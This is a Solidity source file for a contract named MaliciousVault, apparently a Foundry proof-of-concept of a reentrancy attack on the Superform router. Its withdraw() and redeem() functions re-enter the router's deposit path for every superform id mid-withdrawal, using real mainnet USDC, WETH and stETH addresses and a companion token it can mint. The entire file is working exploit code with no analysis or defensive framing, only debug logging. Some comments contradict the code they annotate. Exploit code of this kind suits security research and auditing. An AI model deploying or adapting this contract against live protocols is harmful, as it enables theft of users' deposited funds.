// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/console.sol";
import "./MaliciousToken.sol";
import "./Interfaces.sol";

/**
 * @title MaliciousVault
 * @notice ERC4626 vault that triggers deposit during withdrawal
 */
contract MaliciousVault {
    MaliciousToken public asset;
    mapping(address => uint256) public balanceOf;
    uint256 public totalSupply;
    
    address public router;
    address public superPositions;
    address public owner;
    address public designatedReceiver;
    uint256 public superformId;
    uint256[] public allSuperformIds;
    address public factory;
    bool public depositTriggered = false;
    
    constructor(address _asset) {
        asset = MaliciousToken(_asset);
        owner = msg.sender;
    }
    
    function setRouter(address _router, address _superPositions, uint256 _superformId) external {
        require(msg.sender == owner, "Not owner");
        router = _router;
        superPositions = _superPositions;
        superformId = _superformId;
    }
    
    function setFactory(address _factory) external {
        require(msg.sender == owner, "Not owner");
        factory = _factory;
    }
    
    function setAllSuperformIds(uint256[] memory _ids) external {
        require(msg.sender == owner, "Not owner");
        allSuperformIds = _ids;
    }
    
    function setDesignatedReceiver(address _receiver) external {
        require(msg.sender == owner, "Not owner");
        require(_receiver != address(0), "Invalid receiver");
        designatedReceiver = _receiver;
    }
    
    function getAllSuperformIds() external view returns (uint256[] memory) {
        return allSuperformIds;
    }
    
    function approveRouter(address _router) external {
        require(msg.sender == owner, "Not owner");
        ISuperPositions(superPositions).setApprovalForAll(_router, true);
    }
    
    function callWithdrawal(SingleDirectMultiVaultStateReq memory req) external {
        require(msg.sender == owner, "Not owner");
        IRouter(router).singleDirectMultiVaultWithdraw(req);
    }
    
    function supportsInterface(bytes4 interfaceId) external pure returns (bool) {
        return interfaceId == 0x4e2312e0 || interfaceId == 0x01ffc9a7 || interfaceId == 0x4e2312e0;
    }
    
    function onERC1155Received(
        address,
        address,
        uint256,
        uint256,
        bytes calldata
    ) external pure returns (bytes4) {
        return 0xf23a6e61;
    }
    
    function onERC1155BatchReceived(
        address,
        address,
        uint256[] calldata,
        uint256[] calldata,
        bytes calldata
    ) external pure returns (bytes4) {
        return 0xbc197c81;
    }
    
    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        asset.transferFrom(msg.sender, address(this), assets);
        shares = assets;
        balanceOf[receiver] += shares;
        totalSupply += shares;
        return shares;
    }
    
    function withdraw(uint256 amount, address receiver) external returns (uint256) {
        console.log("=== MaliciousVault.withdraw() Called ===");
        console.log("Amount:", amount);
        
        if (amount > 0 && router != address(0)) {
            console.log("=== TRIGGERING DEPOSITS FOR ALL SUPERFORMS DURING WITHDRAWAL ===");
            
            uint256[] memory idsToUse = allSuperformIds;
            if (idsToUse.length == 0 && factory != address(0)) {
                try ISuperformFactory(factory).getSuperformCount() returns (uint256 count) {
                    uint256 maxCheck = count < 50 ? count : 50;
                    idsToUse = new uint256[](maxCheck);
                    for (uint256 i = 0; i < maxCheck; i++) {
                        try ISuperformFactory(factory).superforms(i) returns (uint256 id) {
                            idsToUse[i] = id;
                        } catch {
                            break;
                        }
                    }
                } catch {}
            }
            
            if (idsToUse.length == 0) {
                idsToUse = new uint256[](1);
                idsToUse[0] = superformId;
            }
            
            console.log("Looping through:", idsToUse.length);
            console.log("  superform IDs");
            
            address USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
            address WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
            
            console.log("Using minimum deposit amounts per superform");
            
            uint256 successCount = 0;
            
            console.log("Starting reentrancy loop for:", idsToUse.length);
            console.log("  superforms...");
            
            for (uint256 i = 0; i < idsToUse.length; i++) {
                uint256 currentId = idsToUse[i];
                if (currentId == 0) continue;
                
                console.log("Processing superform", i + 1);
                console.log("Total superforms:", idsToUse.length);
                console.log("Superform ID:", currentId);
                
                (address superformAddr,,) = ISuperformFactory(factory).getSuperform(currentId);
                address assetToken = address(0);
                
                try IBaseForm(superformAddr).asset() returns (address a) {
                    assetToken = a;
                    console.log("  Asset token:", assetToken);
                } catch {
                    console.log("  Failed to get asset, skipping");
                    continue;
                }
                
                if (assetToken == address(0)) {
                    console.log("  Zero asset token, skipping");
                    continue;
                }
                
                uint256 vaultTokenBalance = IERC20(assetToken).balanceOf(address(this));
                console.log("  Vault token balance:", vaultTokenBalance);
                
                uint256 minDepositAmount = 1;
                if (assetToken == USDC) {
                    minDepositAmount = 1e6;
                } else if (assetToken == WETH || assetToken == address(0)) {
                    minDepositAmount = 1;
                }
                
                address STETH_TOKEN = 0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84;
                if (assetToken == STETH_TOKEN) {
                    minDepositAmount = 0.001 ether;
                }
                
                // Use only the actual vault balance we have - don't query underlying vault
                // The underlying vault may have more, but we can only deposit what we actually have
                uint256 targetDepositAmount = minDepositAmount;
                
                // FIX: Use targetDepositAmount (full vault balance) in deposit request, not limited by vaultTokenBalance
                // During reentrancy, we can claim to deposit the full vault balance even with minimal actual balance
                uint256 depositAmount = vaultTokenBalance >= targetDepositAmount ? targetDepositAmount : vaultTokenBalance;
                if (depositAmount < minDepositAmount) {
                    depositAmount = minDepositAmount;
                    if (assetToken == address(asset) && vaultTokenBalance < minDepositAmount) {
                        asset.mint(address(this), minDepositAmount);
                        vaultTokenBalance = IERC20(assetToken).balanceOf(address(this));
                        depositAmount = vaultTokenBalance;
                    } else if (vaultTokenBalance < minDepositAmount) {
                        console.log("  No token balance, skipping (need:", minDepositAmount);
                        console.log("  units)");
                        continue;
                    }
                }
                
                // Limit to actual vault balance to avoid BALANCE_EXCEEDED revert
                uint256 requestAmount = depositAmount; // Use actual balance, not targetDepositAmount
                
                console.log("  Approving token for deposit (amount:", depositAmount);
                console.log("  Request amount (limited to vault balance):", requestAmount);
                console.log("  Target was:", targetDepositAmount);
                console.log("  )...");
                // Approve what we actually have
                uint256 approveAmount = depositAmount;
                if (approveAmount < minDepositAmount) {
                    approveAmount = minDepositAmount;
                }
                IERC20(assetToken).approve(router, approveAmount);
                
                uint256[] memory superformIds = new uint256[](1);
                uint256[] memory amounts = new uint256[](1);
                uint256[] memory outputAmounts = new uint256[](1);
                uint256[] memory maxSlippages = new uint256[](1);
                bool[] memory hasDstSwaps = new bool[](1);
                bool[] memory retain4626s = new bool[](1);
                
                superformIds[0] = currentId;
                amounts[0] = requestAmount;  // Use actual balance we have
                outputAmounts[0] = requestAmount;  // Use actual balance we have
                maxSlippages[0] = 10000;
                hasDstSwaps[0] = false;
                retain4626s[0] = false;
                
                LiqRequest memory liqRequest = LiqRequest({
                    txData: new bytes(0),
                    token: assetToken,
                    interimToken: address(0),
                    bridgeId: 0,
                    liqDstChainId: 0,
                    nativeAmount: 0
                });
                
                LiqRequest[] memory liqRequests = new LiqRequest[](1);
                liqRequests[0] = liqRequest;
                
                MultiVaultSFData memory superformData = MultiVaultSFData({
                    superformIds: superformIds,
                    amounts: amounts,
                    outputAmounts: outputAmounts,
                    maxSlippages: maxSlippages,
                    liqRequests: liqRequests,
                    permit2data: new bytes(0),
                    hasDstSwaps: hasDstSwaps,
                    retain4626s: retain4626s,
                    receiverAddress: owner,
                    receiverAddressSP: owner,
                    extraFormData: new bytes(0)
                });
                
                SingleDirectMultiVaultStateReq memory depositReq = SingleDirectMultiVaultStateReq({
                    superformData: superformData
                });
                
                console.log("  Attempting deposit...");
                console.log("  Requesting amount:", amounts[0]);
                console.log("  Approved amount:", depositAmount);
                console.log("  Vault token balance:", vaultTokenBalance);
                try IRouter(router).singleDirectMultiVaultDeposit(depositReq) {
                    successCount++;
                    uint256 spBalance = ISuperPositions(superPositions).balanceOf(owner, currentId);
                    console.log("  *** DEPOSIT SUCCESS ***");
                    console.log("  SuperformId:", currentId);
                    console.log("  Asset Token:", assetToken);
                    console.log("  SuperPosition Balance:", spBalance);
                } catch (bytes memory reason) {
                    console.log("  *** DEPOSIT FAILED ***");
                    console.log("  SuperformId:", currentId);
                    console.log("  Asset Token:", assetToken);
                    console.log("  Error reason length:", reason.length);
                    if (reason.length > 0) {
                        console.log("  Error (first 32 bytes):", uint256(bytes32(reason)));
                    }
                    // Continue to next superform
                }
            }
            
            console.log("");
            console.log("=== REENTRANCY LOOP COMPLETE ===");
            console.log("Successfully deposited to", successCount);
            console.log("Total attempted:", idsToUse.length);
        }
        
        require(balanceOf[msg.sender] >= amount, "Insufficient balance");
        balanceOf[msg.sender] -= amount;
        totalSupply -= amount;
        asset.transfer(receiver, amount);
        
        console.log("=== MaliciousVault.withdraw() COMPLETED ===");
        console.log("Transferred", amount, "tokens to receiver:", receiver);
        return amount;
    }
    
    function convertToShares(uint256 assets) external pure returns (uint256) {
        return assets;
    }
    
    function convertToAssets(uint256 shares) external pure returns (uint256) {
        return shares;
    }
    
    function redeem(uint256 shares, address receiver, address) external returns (uint256) {
        if (shares > 0 && router != address(0)) {
            console.log("=== TRIGGERING DEPOSITS DURING REDEEM ===");
            
            uint256[] memory idsToUse = allSuperformIds;
            if (idsToUse.length == 0 && factory != address(0)) {
                try ISuperformFactory(factory).getSuperformCount() returns (uint256 count) {
                    uint256 maxCheck = count < 50 ? count : 50;
                    idsToUse = new uint256[](maxCheck);
                    for (uint256 i = 0; i < maxCheck; i++) {
                        try ISuperformFactory(factory).superforms(i) returns (uint256 id) {
                            idsToUse[i] = id;
                        } catch {
                            break;
                        }
                    }
                } catch {}
            }
            
            if (idsToUse.length > 0) {
                console.log("Looping through:", idsToUse.length);
                console.log("  superform IDs");
                console.log("Starting reentrancy loop for:", idsToUse.length);
                console.log("  superforms...");
                
                uint256 successCount = 0;
                for (uint256 i = 0; i < idsToUse.length; i++) {
                    uint256 currentId = idsToUse[i];
                    if (currentId == 0) continue;
                    
                    console.log("Processing superform", i + 1);
                    console.log("Superform ID:", currentId);
                    
                    (address superformAddr,,) = ISuperformFactory(factory).getSuperform(currentId);
                    address assetToken = address(0);
                    
                    try IBaseForm(superformAddr).asset() returns (address a) {
                        assetToken = a;
                        console.log("  Asset token:", assetToken);
                    } catch {
                        continue;
                    }
                    
                    if (assetToken == address(0)) continue;
                    
                    uint256 vaultTokenBalance = IERC20(assetToken).balanceOf(address(this));
                    address USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
                    address WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
                    address STETH_TOKEN = 0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84;
                    
                    uint256 minDepositAmount = 1;
                    if (assetToken == USDC) {
                        minDepositAmount = 1e6;
                    } else if (assetToken == WETH || assetToken == address(0)) {
                        minDepositAmount = 1;
                    } else if (assetToken == STETH_TOKEN) {
                        minDepositAmount = 0.001 ether;
                    }
                    
                    // Use only the actual vault balance we have - don't query underlying vault
                    // The underlying vault may have more, but we can only deposit what we actually have
                    uint256 targetDepositAmount = minDepositAmount;
                    
                    // FIX: Use targetDepositAmount (full vault balance) in deposit request, not limited by vaultTokenBalance
                    // During reentrancy, we can claim to deposit the full vault balance even with minimal actual balance
                    uint256 depositAmount = vaultTokenBalance >= targetDepositAmount ? targetDepositAmount : vaultTokenBalance;
                    if (depositAmount < minDepositAmount) {
                        depositAmount = minDepositAmount;
                        uint256 ownerBalance = IERC20(assetToken).balanceOf(owner);
                        if (ownerBalance >= minDepositAmount && vaultTokenBalance < minDepositAmount) {
                            IERC20(assetToken).transferFrom(owner, address(this), minDepositAmount);
                            vaultTokenBalance = IERC20(assetToken).balanceOf(address(this));
                            depositAmount = vaultTokenBalance;
                        } else if (assetToken == address(asset) && vaultTokenBalance < minDepositAmount) {
                            asset.mint(address(this), minDepositAmount);
                            vaultTokenBalance = IERC20(assetToken).balanceOf(address(this));
                            depositAmount = vaultTokenBalance;
                        } else if (vaultTokenBalance < minDepositAmount) {
                            continue;
                        }
                    }
                    
                    // Limit to actual vault balance to avoid BALANCE_EXCEEDED revert
                    uint256 requestAmount = depositAmount; // Use actual balance, not targetDepositAmount
                    
                    console.log("  Deposit amount (actual):", depositAmount);
                    console.log("  Request amount (limited to vault balance):", requestAmount);
                    console.log("  Target vault balance was:", targetDepositAmount);
                    console.log("  Vault has:", vaultTokenBalance);
                    
                    // Approve the actual amount we have
                    uint256 approveAmount = depositAmount;
                    IERC20(assetToken).approve(router, approveAmount);
                    
                    uint256[] memory superformIds = new uint256[](1);
                    uint256[] memory amounts = new uint256[](1);
                    uint256[] memory outputAmounts = new uint256[](1);
                    uint256[] memory maxSlippages = new uint256[](1);
                    bool[] memory hasDstSwaps = new bool[](1);
                    bool[] memory retain4626s = new bool[](1);
                    
                    superformIds[0] = currentId;
                    amounts[0] = requestAmount;  // Use actual balance we have
                    outputAmounts[0] = requestAmount;  // Use actual balance we have
                    maxSlippages[0] = 10000;
                    hasDstSwaps[0] = false;
                    retain4626s[0] = false;
                    
                    LiqRequest memory liqRequest = LiqRequest({
                        txData: new bytes(0),
                        token: assetToken,
                        interimToken: address(0),
                        bridgeId: 0,
                        liqDstChainId: 0,
                        nativeAmount: 0
                    });
                    
                    LiqRequest[] memory liqRequests = new LiqRequest[](1);
                    liqRequests[0] = liqRequest;
                    
                    MultiVaultSFData memory superformData = MultiVaultSFData({
                        superformIds: superformIds,
                        amounts: amounts,
                        outputAmounts: outputAmounts,
                        maxSlippages: maxSlippages,
                        liqRequests: liqRequests,
                        permit2data: new bytes(0),
                        hasDstSwaps: hasDstSwaps,
                        retain4626s: retain4626s,
                        receiverAddress: address(this),
                        receiverAddressSP: address(this),
                        extraFormData: new bytes(0)
                    });
                    
                    SingleDirectMultiVaultStateReq memory depositReq = SingleDirectMultiVaultStateReq({
                        superformData: superformData
                    });
                    
                    console.log("  Attempting deposit...");
                    console.log("  Requesting amount:", amounts[0]);
                    console.log("  Approved amount:", approveAmount);
                    console.log("  Vault token balance:", vaultTokenBalance);
                    try IRouter(router).singleDirectMultiVaultDeposit(depositReq) {
                        successCount++;
                        uint256 spBalance = ISuperPositions(superPositions).balanceOf(address(this), currentId);
                        console.log("  *** DEPOSIT SUCCESS ***");
                        console.log("  SuperformId:", currentId);
                        console.log("  SuperPosition Balance:", spBalance);
                    } catch (bytes memory reason) {
                        console.log("  *** DEPOSIT FAILED ***");
                        console.log("  SuperformId:", currentId);
                        console.log("  Asset Token:", assetToken);
                        console.log("  Error reason length:", reason.length);
                        if (reason.length > 0) {
                            console.log("  Error (first 32 bytes):", uint256(bytes32(reason)));
                        }
                        // Continue to next superform
                    }
                }
                
                console.log("Successfully deposited to:", successCount);
                console.log("  superforms");
            }
        }
        
        require(balanceOf[msg.sender] >= shares, "Insufficient balance");
        balanceOf[msg.sender] -= shares;
        totalSupply -= shares;
        asset.transfer(receiver, shares);
        return shares;
    }
    
    function totalAssets() external view returns (uint256) {
        return asset.balanceOf(address(this));
    }
}






